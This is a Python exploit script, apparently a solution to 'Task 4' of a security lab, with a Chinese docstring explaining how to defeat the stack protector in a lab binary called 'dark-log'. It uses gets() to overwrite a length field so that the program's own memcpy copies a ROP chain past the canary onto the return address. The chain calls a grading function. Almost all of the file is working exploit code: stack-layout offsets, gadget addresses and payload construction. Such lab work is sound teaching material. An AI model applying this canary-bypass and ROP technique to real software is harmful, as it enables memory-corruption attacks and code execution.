#!/usr/bin/env python3
"""Task 4: 利用 `dark-log` 自己的 `memcpy()` 绕过 Stack Protector。

`dark-log` 在 `input()` 中开启了 Stack Protector，`gets()` 一旦写穿到
`0x...118` 处的 canary 就会在函数返回前被 `__stack_chk_fail` 拦下。但它自己
的 `memcpy(f.logMsg + f.len, f.expression, 128)` 提供了第二条写路径：

    [rbp-0x120]  char expression[128]   <- gets() 写这里
    [rbp-0x0a0]  char logMsg[128]       <- memcpy() 的目的地
    [rbp-0x020]  int  len               <- 可被 gets() 覆写
    [rbp-0x008]  canary
    [rbp+0x000]  saved rbp
    [rbp+0x008]  return address

`len` 在 `gets()` 之后才被读取，把它设成 `0xa8`，目的地就从 `logMsg` 越到
`rbp+8`——正好跳过 canary，把 `expression` 的前 128 字节（我们的 ROP 链）
原样搬到返回地址上。`gets()` 自己的输入只写到 `len` 为止（256+4 字节），
不碰 canary，于是 canary 校验通过，`leave; ret` 弹到链上。

gadget 与 Task 3 相同，取自 `__libc_csu_init` 的尾声：

    0x4018a3  pop %rdi; ret
    0x4018a4  ret           栈对齐
    0x401677  grade_eval
"""
import struct
import sys

COPY_LEN = 128  # memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression))
LEN_OFFSET = 0x100  # int len 相对 expression 起始处的偏移
LOG_MSG = 0x80  # logMsg 相对 expression 起始处的偏移
RETURN_ADDRESS = 0x128  # rbp+8 相对 expression 起始处的偏移

POP_RDI_RET = 0x4018A3  # __libc_csu_init 尾声中的 5f c3
RET = 0x4018A4  # 用于栈对齐的单个 c3
GRADE_EVAL = 0x401677


def p64(value):
    return struct.pack("<Q", value)


# memcpy 的起点 = expression + LOG_MSG + len，让它落在返回地址上
forged_len = RETURN_ADDRESS - LOG_MSG
assert forged_len == 0xA8

chain = p64(POP_RDI_RET) + p64(4) + p64(RET) + p64(GRADE_EVAL)
assert len(chain) < COPY_LEN

payload = chain.ljust(LEN_OFFSET, b"B") + struct.pack("<I", forged_len)

sys.stdout.buffer.write(payload)
